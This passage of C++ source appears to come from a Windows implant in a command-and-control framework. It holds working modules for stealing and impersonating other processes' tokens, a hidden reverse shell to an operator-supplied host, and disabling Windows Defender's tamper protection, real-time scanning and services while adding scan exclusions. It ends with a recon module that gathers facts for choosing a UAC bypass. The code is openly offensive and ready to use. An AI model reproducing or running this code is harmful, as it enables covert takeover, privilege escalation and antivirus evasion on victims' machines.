    if (!DuplicateTokenEx(tok, MAXIMUM_ALLOWED, nullptr, SecurityImpersonation,
                          TokenImpersonation, &dup)) {
        err = "DuplicateTokenEx err=" + std::to_string(GetLastError());
        CloseHandle(tok); return nullptr;
    }
    CloseHandle(tok);
    return dup;
}

json::Value handle(const json::Value& p) {
    std::string action = p["action"].str();

    if (action == "whoami") {
        bool elev = false; std::string who = current_identity(&elev);
        DWORD sess = 0; ProcessIdToSessionId(GetCurrentProcessId(), &sess);
        return json::ok_resp({
            {"identity",  json::Value(who)},
            {"elevated",  json::Value(elev)},
            {"pid",       json::Value((double)GetCurrentProcessId())},
            {"session",   json::Value((double)sess)},
            {"se_debug_held",      json::Value(holds_priv(SE_DEBUG_NAME))},
            {"se_impersonate_held",json::Value(holds_priv(SE_IMPERSONATE_NAME))},
            {"note", json::Value(std::string("token theft rung requires BOTH se_debug and "
                   "se_impersonate => elevated agent only; standard foothold = honest refusal"))},
        });
    }

    if (action == "list") {
        json::Array rows; int capped = 0;
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap == INVALID_HANDLE_VALUE) return json::err_resp("snapshot failed");
        PROCESSENTRY32W pe{}; pe.dwSize = sizeof(pe);
        if (Process32FirstW(snap, &pe)) do {
            if (capped++ >= 250) break;
            DWORD oe = 0;
            Tok t = proc_token(pe.th32ProcessID, true, &oe);
            std::wstring wp(pe.szExeFile);
            std::string nm; for (wchar_t wc : wp) nm += (char)wc;
            json::Object r;
            r["pid"]   = json::Value((double)pe.th32ProcessID);
            r["name"]  = json::Value(nm);
            r["user"]  = json::Value(t.ok ? t.user : std::string("(locked err " + std::to_string(oe) + ")"));
            r["token_elevation_type"] = json::Value((double)t.elev);
            rows.push_back(json::Value(r));
        } while (Process32NextW(snap, &pe));
        CloseHandle(snap);
        return json::ok_resp({{"processes", json::Value(rows)},
                              {"self", json::Value(current_identity())}});
    }

    if (action == "steal") {
        DWORD pid = (DWORD)p["pid"].num(0);
        if (!pid) return json::err_resp("steal needs {pid}");
        bool persist = p["persist"].boolean(false);
        std::string err; HANDLE dup = dup_theft(pid, err);
        if (!dup) return json::err_resp(err);
        std::string who = "?";
        DWORD need = 0;
        if (GetTokenInformation(dup, TokenUser, nullptr, 0, &need) || need) {
            std::vector<char> buf(need);
            if (GetTokenInformation(dup, TokenUser, buf.data(), need, &need)) {
                auto* tu = (TOKEN_USER*)buf.data();
                who = sid_name(tu->User.Sid); if (who.empty()) who = sid_str(tu->User.Sid);
            }
        }
        BOOL imp = ImpersonateLoggedOnUser(dup);
        std::string now = current_identity();       // thread now wears the stolen token
        if (!persist) RevertToSelf();               // proof, not sticky state
        CloseHandle(dup);
        if (!imp) return json::err_resp("ImpersonateLoggedOnUser err=" + std::to_string(GetLastError()));
        return json::ok_resp({
            {"stolen_from_pid", json::Value((double)pid)},
            {"token_user",      json::Value(who)},
            {"impersonated_as", json::Value(now)},
            {"persisting",      json::Value(persist)},
            {"mitre",           json::Value(std::string("T1134"))},
        });
    }

    if (action == "spawn") {
        DWORD pid = (DWORD)p["pid"].num(0);
        std::string cmd = p["cmd"].str();
        if (!pid || cmd.empty()) return json::err_resp("spawn needs {pid, cmd}");
        std::string err; HANDLE dup = dup_theft(pid, err);
        if (!dup) return json::err_resp(err);
        if (!enable_priv(SE_IMPERSONATE_NAME) && !holds_priv(SE_IMPERSONATE_NAME)) {
            CloseHandle(dup);
            return json::err_resp("SeImpersonatePrivilege unavailable — spending a stolen "
                                  "token needs an ELEVATED agent (T1134.002 gate)");
        }
        STARTUPINFOW si{}; si.cb = sizeof(si); PROCESS_INFORMATION pi{};
        std::wstring w; for (unsigned char c : cmd) w += (wchar_t)c;
        BOOL ok = CreateProcessWithTokenW(dup, LOGON_WITH_PROFILE, nullptr, &w[0],
                                          CREATE_NEW_CONSOLE, nullptr, nullptr, &si, &pi);
        DWORD e = GetLastError(); CloseHandle(dup);
        if (!ok) return json::err_resp("CreateProcessWithTokenW err=" + std::to_string(e) +
            " (from SYSTEM targets the agent must be admin-High; from other-users' "
            "targets the caller needs rights too)");
        std::string target = proc_token(pid, true, nullptr).user;
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        return json::ok_resp({
            {"child_pid",   json::Value((double)pi.dwProcessId)},
            {"ran_as",      json::Value(target)},
            {"mitre",       json::Value(std::string("T1134.002"))},
            {"proof",       json::Value(std::string("Get integrity of child: whoami /groups on it, "
                                     "or 'token list' and look for the child's owner"))},
        });
    }

    if (action == "revert") {
        RevertToSelf();
        return json::ok_resp({{"identity", json::Value(current_identity())},
                              {"message", json::Value(std::string("thread impersonation cleared"))}});
    }
    return json::err_resp("token action must be whoami|list|steal|spawn|revert");
}

} // namespace token_mod


// ─────────────────────────────────────────────────────────────────────────────
// Module 6 — Reverse Shell
// Spawns cmd.exe (or powershell.exe) and connects its stdin/stdout/stderr
// directly back to the operator over a raw TCP socket.
// Traffic bypasses the C2 server for speed — the JSON channel is only used
// for the start/stop/status control commands.
// ─────────────────────────────────────────────────────────────────────────────
namespace shell_mod {

struct ShellState {
    HANDLE proc    = nullptr;           // shell process handle
    HANDLE h_in    = nullptr;           // write end → shell stdin
    HANDLE h_out   = nullptr;           // read end  ← shell stdout+stderr
    SOCKET sock    = INVALID_SOCKET;    // raw socket to operator
    HANDLE t_in    = nullptr;           // relay thread: socket → shell
    HANDLE t_out   = nullptr;           // relay thread: shell   → socket
    bool   running = false;
    DWORD  pid     = 0;
};

static ShellState g_sh;
static std::mutex g_sh_mtx;

// ── Relay thread: operator keystrokes → shell stdin ──────────────────────────
static DWORD WINAPI thr_sock_to_shell(LPVOID) {
    char buf[4096];
    while (g_sh.running) {
        int n = recv(g_sh.sock, buf, sizeof(buf), 0);
        if (n <= 0) break;
        DWORD written = 0;
        if (!WriteFile(g_sh.h_in, buf, (DWORD)n, &written, nullptr)) break;
    }
    // Connection dropped — kill the shell so the other thread also exits
    if (g_sh.proc) TerminateProcess(g_sh.proc, 0);
    return 0;
}

// ── Relay thread: shell stdout/stderr → operator socket ──────────────────────
static DWORD WINAPI thr_shell_to_sock(LPVOID) {
    char buf[4096];
    DWORD n = 0;
    while (g_sh.running) {
        if (!ReadFile(g_sh.h_out, buf, sizeof(buf), &n, nullptr) || n == 0) break;
        if (send(g_sh.sock, buf, (int)n, 0) == SOCKET_ERROR) break;
    }
    g_sh.running = false;
    // Close socket so the operator's listener sees EOF
    if (g_sh.sock != INVALID_SOCKET) {
        shutdown(g_sh.sock, SD_BOTH);
        closesocket(g_sh.sock);
        g_sh.sock = INVALID_SOCKET;
    }
    return 0;
}

// ── Start ─────────────────────────────────────────────────────────────────────
static json::Value do_start(const json::Value& p) {
    std::string lhost     = p["lhost"].str();
    int         lport     = (int)p["lport"].num(4445);
    std::string shell_exe = p["shell"].str("cmd.exe");  // or powershell.exe

    if (lhost.empty()) return json::err_resp("lhost is required");

    // ── Pipes ──────────────────────────────────────────────────────────────
    SECURITY_ATTRIBUTES sa{ sizeof(SECURITY_ATTRIBUTES), nullptr, TRUE };
    HANDLE r_stdin = nullptr, w_stdin = nullptr;
    HANDLE r_stdout = nullptr, w_stdout = nullptr;

    if (!CreatePipe(&r_stdin,  &w_stdin,  &sa, 0) ||
        !CreatePipe(&r_stdout, &w_stdout, &sa, 0))
        return json::err_resp("CreatePipe failed: " + std::to_string(GetLastError()));

    // Operator-side ends must NOT be inherited
    SetHandleInformation(w_stdin,  HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(r_stdout, HANDLE_FLAG_INHERIT, 0);

    // ── Spawn shell ────────────────────────────────────────────────────────
    STARTUPINFOW si{};
    si.cb          = sizeof(si);
    si.hStdInput   = r_stdin;
    si.hStdOutput  = w_stdout;
    si.hStdError   = w_stdout;          // merge stderr → stdout
    si.dwFlags     = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    std::wstring wshell(shell_exe.begin(), shell_exe.end());
    PROCESS_INFORMATION pi{};
    if (!CreateProcessW(nullptr, &wshell[0], nullptr, nullptr,
                        TRUE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        CloseHandle(r_stdin);  CloseHandle(w_stdin);
        CloseHandle(r_stdout); CloseHandle(w_stdout);
        return json::err_resp("CreateProcess(" + shell_exe + ") failed: "
                              + std::to_string(GetLastError()));
    }
    CloseHandle(pi.hThread);
    CloseHandle(r_stdin);   // now owned by child
    CloseHandle(w_stdout);  // now owned by child

    // ── Connect directly to operator's listener ────────────────────────────
    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    addrinfo hints{}, *res = nullptr;
    hints.ai_family = AF_INET; hints.ai_socktype = SOCK_STREAM;

    if (getaddrinfo(lhost.c_str(), std::to_string(lport).c_str(), &hints, &res) != 0 || !res) {
        TerminateProcess(pi.hProcess, 0); CloseHandle(pi.hProcess);
        CloseHandle(w_stdin); CloseHandle(r_stdout); closesocket(sock);
        return json::err_resp("DNS resolution failed for: " + lhost);
    }

    // Short timeout for the initial connect; remove it after (shell is long-lived)
    DWORD to_ms = 8000;
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (char*)&to_ms, sizeof(to_ms));
    setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, (char*)&to_ms, sizeof(to_ms));

    if (connect(sock, res->ai_addr, (int)res->ai_addrlen) != 0) {
        freeaddrinfo(res);
        TerminateProcess(pi.hProcess, 0); CloseHandle(pi.hProcess);
        CloseHandle(w_stdin); CloseHandle(r_stdout); closesocket(sock);
        return json::err_resp("TCP connect failed to " + lhost + ":"
                              + std::to_string(lport));
    }
    freeaddrinfo(res);

    DWORD zero = 0;
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (char*)&zero, sizeof(zero));
    setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, (char*)&zero, sizeof(zero));

    // ── Store state + start relay threads ─────────────────────────────────
    g_sh.proc    = pi.hProcess;
    g_sh.pid     = pi.dwProcessId;
    g_sh.h_in    = w_stdin;
    g_sh.h_out   = r_stdout;
    g_sh.sock    = sock;
    g_sh.running = true;

    g_sh.t_in  = CreateThread(nullptr, 0, thr_sock_to_shell, nullptr, 0, nullptr);
    g_sh.t_out = CreateThread(nullptr, 0, thr_shell_to_sock, nullptr, 0, nullptr);

    return json::ok_resp({
        {"message", json::Value(std::string("Reverse shell → ") + lhost
                                + ":" + std::to_string(lport))},
        {"pid",     json::Value((double)g_sh.pid)},
        {"shell",   json::Value(shell_exe)},
    });
}

// ── Stop ──────────────────────────────────────────────────────────────────────
static json::Value do_stop() {
    if (!g_sh.running) return json::err_resp("No active shell");
    g_sh.running = false;
    if (g_sh.proc) {
        TerminateProcess(g_sh.proc, 0);
        WaitForSingleObject(g_sh.proc, 2000);
        CloseHandle(g_sh.proc); g_sh.proc = nullptr;
    }
    if (g_sh.sock != INVALID_SOCKET) {
        shutdown(g_sh.sock, SD_BOTH);
        closesocket(g_sh.sock); g_sh.sock = INVALID_SOCKET;
    }
    if (g_sh.h_in)  { CloseHandle(g_sh.h_in);  g_sh.h_in  = nullptr; }
    if (g_sh.h_out) { CloseHandle(g_sh.h_out); g_sh.h_out = nullptr; }
    if (g_sh.t_in)  { WaitForSingleObject(g_sh.t_in,  1000); CloseHandle(g_sh.t_in);  g_sh.t_in  = nullptr; }
    if (g_sh.t_out) { WaitForSingleObject(g_sh.t_out, 1000); CloseHandle(g_sh.t_out); g_sh.t_out = nullptr; }
    g_sh.pid = 0;
    return json::ok_resp({{"message", json::Value(std::string("Shell terminated"))}});
}

// ── Public API ────────────────────────────────────────────────────────────────
json::Value handle(const json::Value& p) {
    std::string action = p["action"].str();
    std::lock_guard<std::mutex> lk(g_sh_mtx);

    if (action == "start") {
        if (g_sh.running) return json::err_resp("Shell already running — stop it first");
        return do_start(p);
    }
    if (action == "stop")   return do_stop();
    if (action == "status") {
        bool alive = g_sh.running;
        // Double-check: process may have exited on its own
        if (alive && g_sh.proc) {
            DWORD ec = STILL_ACTIVE;
            if (GetExitCodeProcess(g_sh.proc, &ec) && ec != STILL_ACTIVE) {
                do_stop(); alive = false;
            }
        }
        return json::ok_resp({
            {"running", json::Value(alive)},
            {"pid",     json::Value((double)g_sh.pid)},
        });
    }
    return json::err_resp("Unknown shell action: " + action
                          + ". Use: start | stop | status");
}

void cleanup() {
    std::lock_guard<std::mutex> lk(g_sh_mtx);
    if (g_sh.running) do_stop();
}

} // namespace shell_mod


// ─────────────────────────────────────────────────────────────────────────────
// Module 7 — Windows Defender Controller
// Disable / enable Defender using layered methods:
//   1. Tamper Protection registry (SYSTEM-level, may fail w/o SYSTEM token)
//   2. Policy registry keys        (admin, persistent across reboots)
//   3. Real-Time Protection keys   (admin, immediate registry flag)
//   4. PowerShell Set-MpPreference (admin, immediate API call)
//   5. SCM: stop + disable WinDefend & WdNisSvc services
// Each step is attempted independently; per-step success is reported.
// ─────────────────────────────────────────────────────────────────────────────
namespace defender_mod {

// ── Low-level helpers ─────────────────────────────────────────────────────────

// Spawn a process hidden and wait for it; optionally capture exit code.
static bool run_hidden(const std::string& cmd_utf8, DWORD* ec_out = nullptr,
                       DWORD timeout_ms = 20000) {
    int wn = MultiByteToWideChar(CP_UTF8, 0, cmd_utf8.c_str(), -1, nullptr, 0);
    std::wstring wcmd(wn - 1, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, cmd_utf8.c_str(), -1, &wcmd[0], wn);

    STARTUPINFOW si{};
    si.cb = sizeof(si); si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi{};
    if (!CreateProcessW(nullptr, &wcmd[0], nullptr, nullptr, FALSE,
                        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi))
        return false;
    CloseHandle(pi.hThread);
    WaitForSingleObject(pi.hProcess, timeout_ms);
    if (ec_out) GetExitCodeProcess(pi.hProcess, ec_out);
    CloseHandle(pi.hProcess);
    return true;
}

// Helper: run powershell command hidden, return true on exit-code 0
static bool run_ps(const std::string& ps_cmd) {
    DWORD ec = 1;
    run_hidden("powershell.exe -NonInteractive -WindowStyle Hidden "
               "-ExecutionPolicy Bypass -Command \"" + ps_cmd + "\"", &ec);
    return ec == 0;
}

// Set a registry DWORD, creating the key if needed
static bool reg_set(HKEY root, const char* sub, const char* name, DWORD val) {
    HKEY hk; DWORD disp;
    if (RegCreateKeyExA(root, sub, 0, nullptr, REG_OPTION_NON_VOLATILE,
                        KEY_SET_VALUE, nullptr, &hk, &disp) != ERROR_SUCCESS)
        return false;
    bool ok = RegSetValueExA(hk, name, 0, REG_DWORD,
                             (const BYTE*)&val, sizeof(val)) == ERROR_SUCCESS;
    RegCloseKey(hk);
    return ok;
}

// Delete a registry DWORD value
static bool reg_del(HKEY root, const char* sub, const char* name) {
    HKEY hk;
    if (RegOpenKeyExA(root, sub, 0, KEY_SET_VALUE, &hk) != ERROR_SUCCESS) return false;
    bool ok = RegDeleteValueA(hk, name) == ERROR_SUCCESS;
    RegCloseKey(hk); return ok;
}

// Read a registry DWORD (-1 = absent/error)
static int reg_get(HKEY root, const char* sub, const char* name) {
    HKEY hk;
    if (RegOpenKeyExA(root, sub, 0, KEY_QUERY_VALUE, &hk) != ERROR_SUCCESS) return -1;
    DWORD val = 0, sz = sizeof(val), type;
    bool ok = RegQueryValueExA(hk, name, nullptr, &type,
                               (BYTE*)&val, &sz) == ERROR_SUCCESS;
    RegCloseKey(hk);
    return ok ? (int)val : -1;
}

// Enumerate registry value names under a key
static json::Array reg_enum_values(HKEY root, const char* sub) {
    json::Array arr;
    HKEY hk;
    if (RegOpenKeyExA(root, sub, 0, KEY_QUERY_VALUE, &hk) != ERROR_SUCCESS) return arr;
    char nm[2048]; DWORD nm_sz = sizeof(nm);
    for (DWORD i = 0;
         RegEnumValueA(hk, i, nm, &nm_sz, nullptr, nullptr, nullptr, nullptr) == ERROR_SUCCESS;
         ++i, nm_sz = sizeof(nm))
        arr.push_back(json::Value(std::string(nm)));
    RegCloseKey(hk);
    return arr;
}

// Query a service's current state as a string
static std::string svc_state(const char* name) {
    SC_HANDLE scm = OpenSCManagerA(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!scm) return "access_denied";
    SC_HANDLE svc = OpenServiceA(scm, name, SERVICE_QUERY_STATUS);
    if (!svc) { CloseServiceHandle(scm); return "not_found"; }
    SERVICE_STATUS ss{};
    QueryServiceStatus(svc, &ss);
    CloseServiceHandle(svc); CloseServiceHandle(scm);
    switch (ss.dwCurrentState) {
        case SERVICE_RUNNING:       return "running";
        case SERVICE_STOPPED:       return "stopped";
        case SERVICE_PAUSED:        return "paused";
        case SERVICE_START_PENDING: return "starting";
        case SERVICE_STOP_PENDING:  return "stopping";
        default: return "unknown";
    }
}

// Stop + optionally disable a service, returns true if stop was accepted
static bool svc_stop_disable(const char* name, bool disable = true) {
    SC_HANDLE scm = OpenSCManagerA(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!scm) return false;
    SC_HANDLE svc = OpenServiceA(scm, name,
        SERVICE_STOP | SERVICE_CHANGE_CONFIG | SERVICE_QUERY_STATUS);
    bool ok = false;
    if (svc) {
        if (disable)
            ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, SERVICE_DISABLED,
                SERVICE_NO_CHANGE, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr);
        SERVICE_STATUS ss{};
        ok = (ControlService(svc, SERVICE_CONTROL_STOP, &ss) != 0);
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
    return ok;
}

// Start + enable a service, returns true if start was accepted
static bool svc_start_enable(const char* name) {
    SC_HANDLE scm = OpenSCManagerA(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!scm) return false;
    SC_HANDLE svc = OpenServiceA(scm, name,
        SERVICE_START | SERVICE_CHANGE_CONFIG);
    bool ok = false;
    if (svc) {
        ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, SERVICE_AUTO_START,
            SERVICE_NO_CHANGE, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr);
        ok = (StartServiceA(svc, 0, nullptr) != 0);
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
    return ok;
}

// ── status ────────────────────────────────────────────────────────────────────
static json::Value do_status() {
    // Tamper Protection: 5=on, 4=off(managed), 0=off
    int tp = reg_get(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows Defender\\Features", "TamperProtection");

    int dis_asp = reg_get(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Policies\\Microsoft\\Windows Defender", "DisableAntiSpyware");

    int dis_rtm = reg_get(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection",
        "DisableRealtimeMonitoring");

    json::Object o;
    o["status"]              = json::Value(std::string("ok"));
    o["windefend_service"]   = json::Value(svc_state("WinDefend"));
    o["wdnissvc_service"]    = json::Value(svc_state("WdNisSvc"));
    o["tamper_protection"]   = json::Value(tp == 5 ? std::string("enabled(5)")
                                         : tp == 0 ? std::string("disabled(0)")
                                         : std::string("value=" + std::to_string(tp)));
    o["policy_disabled"]     = json::Value(dis_asp == 1);
    o["realtime_disabled"]   = json::Value(dis_rtm == 1);
    o["exclusion_paths"]     = json::Value(reg_enum_values(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths"));
    o["exclusion_processes"] = json::Value(reg_enum_values(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Processes"));
    o["exclusion_extensions"]= json::Value(reg_enum_values(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Extensions"));
    return json::Value(o);
}

// ── disable ───────────────────────────────────────────────────────────────────
static json::Value do_disable() {
    json::Array steps;
    auto step = [&](const char* name, bool ok) {
        json::Object s;
        s["step"]    = json::Value(std::string(name));
        s["success"] = json::Value(ok);
        steps.push_back(json::Value(s));
    };

    // Step 1 — Tamper Protection off (requires SYSTEM; often fails at admin level)
    step("tamper_protection_off",
         reg_set(HKEY_LOCAL_MACHINE,
                 "SOFTWARE\\Microsoft\\Windows Defender\\Features",
                 "TamperProtection", 0));

    // Step 2 — Policy: DisableAntiSpyware / DisableAntiVirus
    bool p1 = reg_set(HKEY_LOCAL_MACHINE,
                      "SOFTWARE\\Policies\\Microsoft\\Windows Defender",
                      "DisableAntiSpyware", 1);
    bool p2 = reg_set(HKEY_LOCAL_MACHINE,
                      "SOFTWARE\\Policies\\Microsoft\\Windows Defender",
                      "DisableAntiVirus", 1);
    step("policy_DisableAntiSpyware+AntiVirus", p1 && p2);

    // Step 3 — Real-Time Protection policy keys
    const char* RT = "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection";
    step("policy_realtime_protection_keys",
         reg_set(HKEY_LOCAL_MACHINE, RT, "DisableRealtimeMonitoring",  1) &&
         reg_set(HKEY_LOCAL_MACHINE, RT, "DisableBehaviorMonitoring",  1) &&
         reg_set(HKEY_LOCAL_MACHINE, RT, "DisableOnAccessProtection",  1) &&
         reg_set(HKEY_LOCAL_MACHINE, RT, "DisableScanOnRealtimeEnable",1) &&
         reg_set(HKEY_LOCAL_MACHINE, RT, "DisableIOAVProtection",      1));

    // Step 4 — PowerShell Set-MpPreference (requires admin + Tamper off)
    step("powershell_Set-MpPreference",
         run_ps("Set-MpPreference "
                "-DisableRealtimeMonitoring $true "
                "-DisableBehaviorMonitoring $true "
                "-DisableBlockAtFirstSeen $true "
                "-DisableIOAVProtection $true "
                "-DisablePrivacyMode $true "
                "-DisableArchiveScanning $true "
                "-DisableIntrusionPreventionSystem $true "
                "-MAPSReporting Disabled "
                "-SubmitSamplesConsent NeverSend"));

    // Step 5 — Stop & disable services
    step("service_WinDefend_stop",  svc_stop_disable("WinDefend",  true));
    step("service_WdNisSvc_stop",   svc_stop_disable("WdNisSvc",   true));
    step("service_WdFilter_stop",   svc_stop_disable("WdFilter",   true));

    return json::ok_resp({
        {"steps", json::Value(steps)},
        {"note",  json::Value(std::string(
            "Admin rights needed; SYSTEM token needed for Tamper Protection. "
            "Registry keys survive reboots. Services restart on next boot unless disabled."))}
    });
}

// ── enable ────────────────────────────────────────────────────────────────────
static json::Value do_enable() {
    json::Array steps;
    auto step = [&](const char* name, bool ok) {
        json::Object s;
        s["step"]    = json::Value(std::string(name));
        s["success"] = json::Value(ok);
        steps.push_back(json::Value(s));
    };

    // Re-enable Tamper Protection
    step("tamper_protection_on",
         reg_set(HKEY_LOCAL_MACHINE,
                 "SOFTWARE\\Microsoft\\Windows Defender\\Features",
                 "TamperProtection", 5));

    // Remove policy keys
    step("remove_policy_DisableAntiSpyware",
         reg_del(HKEY_LOCAL_MACHINE,
                 "SOFTWARE\\Policies\\Microsoft\\Windows Defender",
                 "DisableAntiSpyware"));
    step("remove_policy_DisableAntiVirus",
         reg_del(HKEY_LOCAL_MACHINE,
                 "SOFTWARE\\Policies\\Microsoft\\Windows Defender",
                 "DisableAntiVirus"));

    // Remove real-time protection keys
    const char* RT = "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection";
    step("remove_policy_realtime_keys",
         reg_del(HKEY_LOCAL_MACHINE, RT, "DisableRealtimeMonitoring") |
         reg_del(HKEY_LOCAL_MACHINE, RT, "DisableBehaviorMonitoring") |
         reg_del(HKEY_LOCAL_MACHINE, RT, "DisableOnAccessProtection") |
         reg_del(HKEY_LOCAL_MACHINE, RT, "DisableScanOnRealtimeEnable") |
         reg_del(HKEY_LOCAL_MACHINE, RT, "DisableIOAVProtection"));

    // Re-enable via PowerShell
    step("powershell_Set-MpPreference_restore",
         run_ps("Set-MpPreference "
                "-DisableRealtimeMonitoring $false "
                "-DisableBehaviorMonitoring $false "
                "-DisableBlockAtFirstSeen $false "
                "-DisableIOAVProtection $false "
                "-MAPSReporting Advanced "
                "-SubmitSamplesConsent SendSafeSamples"));

    // Re-enable and start services
    step("service_WinDefend_start", svc_start_enable("WinDefend"));
    step("service_WdNisSvc_start",  svc_start_enable("WdNisSvc"));

    return json::ok_resp({{"steps", json::Value(steps)}});
}

// ── exclusions ────────────────────────────────────────────────────────────────
static json::Value do_add_exclusion(const json::Value& p) {
    std::string path    = p["path"].str();
    std::string process = p["process"].str();
    std::string ext     = p["extension"].str();

    json::Array results;
    if (!path.empty()) {
        bool ok = run_ps("Add-MpPreference -ExclusionPath '" + path + "'");
        json::Object o; o["path"] = json::Value(path); o["success"] = json::Value(ok);
        results.push_back(json::Value(o));
    }
    if (!process.empty()) {
        bool ok = run_ps("Add-MpPreference -ExclusionProcess '" + process + "'");
        json::Object o; o["process"] = json::Value(process); o["success"] = json::Value(ok);
        results.push_back(json::Value(o));
    }
    if (!ext.empty()) {
        bool ok = run_ps("Add-MpPreference -ExclusionExtension '" + ext + "'");
        json::Object o; o["extension"] = json::Value(ext); o["success"] = json::Value(ok);
        results.push_back(json::Value(o));
    }
    if (results.empty()) return json::err_resp("Provide at least one of: path, process, extension");
    return json::ok_resp({{"added", json::Value(results)}});
}

static json::Value do_remove_exclusion(const json::Value& p) {
    std::string path    = p["path"].str();
    std::string process = p["process"].str();
    std::string ext     = p["extension"].str();

    json::Array results;
    if (!path.empty()) {
        bool ok = run_ps("Remove-MpPreference -ExclusionPath '" + path + "'");
        json::Object o; o["path"] = json::Value(path); o["success"] = json::Value(ok);
        results.push_back(json::Value(o));
    }
    if (!process.empty()) {
        bool ok = run_ps("Remove-MpPreference -ExclusionProcess '" + process + "'");
        json::Object o; o["process"] = json::Value(process); o["success"] = json::Value(ok);
        results.push_back(json::Value(o));
    }
    if (!ext.empty()) {
        bool ok = run_ps("Remove-MpPreference -ExclusionExtension '" + ext + "'");
        json::Object o; o["extension"] = json::Value(ext); o["success"] = json::Value(ok);
        results.push_back(json::Value(o));
    }
    if (results.empty()) return json::err_resp("Provide at least one of: path, process, extension");
    return json::ok_resp({{"removed", json::Value(results)}});
}

static json::Value do_list_exclusions() {
    json::Object o;
    o["status"]    = json::Value(std::string("ok"));
    o["paths"]     = json::Value(reg_enum_values(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths"));
    o["processes"] = json::Value(reg_enum_values(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Processes"));
    o["extensions"]= json::Value(reg_enum_values(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Extensions"));
    return json::Value(o);
}

// ── Public API ────────────────────────────────────────────────────────────────
json::Value handle(const json::Value& p) {
    std::string action = p["action"].str();
    if (action == "status")           return do_status();
    if (action == "disable")          return do_disable();
    if (action == "enable")           return do_enable();
    if (action == "add_exclusion")    return do_add_exclusion(p);
    if (action == "remove_exclusion") return do_remove_exclusion(p);
    if (action == "list_exclusions")  return do_list_exclusions();
    return json::err_resp("Unknown defender action: " + action
        + ". Use: status | disable | enable | add_exclusion | remove_exclusion | list_exclusions");
}

} // namespace defender_mod


// ─────────────────────────────────────────────────────────────────────────────
// RECON module — read-only target facts for UAC-vector selection.
// Pure registry/token/session APIs: NO process spawns, NO writes. The
// verdict logic deliberately lives operator-side (agent/uac_vector_matrix.py)
// so technique-status updates never require rebuilding the implant.

#include <cstdlib>

namespace recon_mod {

static std::string reg_str(HKEY root, const char* sub, const char* name) {
    HKEY hk;
    if (RegOpenKeyExA(root, sub, 0, KEY_QUERY_VALUE, &hk) != ERROR_SUCCESS) return "";
    char buf[512]; DWORD sz = sizeof(buf), type = 0;
    std::string out;
    if (RegQueryValueExA(hk, name, nullptr, &type, (BYTE*)buf, &sz) == ERROR_SUCCESS &&
        (type == REG_SZ || type == REG_EXPAND_SZ)) {
        out.assign(buf, sz);
        while (!out.empty() && out.back() == '\0') out.pop_back();
    }
    RegCloseKey(hk);
    return out;
}

static int reg_dword(HKEY root, const char* sub, const char* name) {
    HKEY hk;
    if (RegOpenKeyExA(root, sub, 0, KEY_QUERY_VALUE, &hk) != ERROR_SUCCESS) return -1;
    DWORD v = 0, sz = sizeof(v), type = 0;
    int out = -1;
    if (RegQueryValueExA(hk, name, nullptr, &type, (BYTE*)&v, &sz) == ERROR_SUCCESS
        && type == REG_DWORD) out = (int)v;
    RegCloseKey(hk);
    return out;
}

static std::string expand_str(const char* spec) {
    char buf[MAX_PATH];
    DWORD n = ExpandEnvironmentStringsA(spec, buf, MAX_PATH);
    if (n == 0 || n > MAX_PATH) return "";
    return std::string(buf);
}

static bool path_exists(const std::string& p) {
    return !p.empty() && PathFileExistsA(p.c_str()) != FALSE;
}

static bool in_local_admins() {
    BOOL member = FALSE;
    SID* sid = nullptr;
    SID_IDENTIFIER_AUTHORITY nt = SECURITY_NT_AUTHORITY;
    // MinGW declares the 11-arg macro form (9 sub-authority slots)
    if (AllocateAndInitializeSid(&nt, 2, SECURITY_BUILTIN_DOMAIN_RID,
                                 DOMAIN_ALIAS_RID_ADMINS,
                                 0, 0, 0, 0, 0, 0, &sid) && sid) {
        if (!CheckTokenMembership(nullptr, sid, &member)) member = FALSE;
        FreeSid(sid);
    }
    return member != FALSE;
}

static json::Value facts() {
    using json::Object;
    const char* NTCV = "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion";
    const char* POL  = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System";

    // ── OS ─
    long build = strtol(reg_str(HKEY_LOCAL_MACHINE, NTCV, "CurrentBuildNumber").c_str(), nullptr, 10);
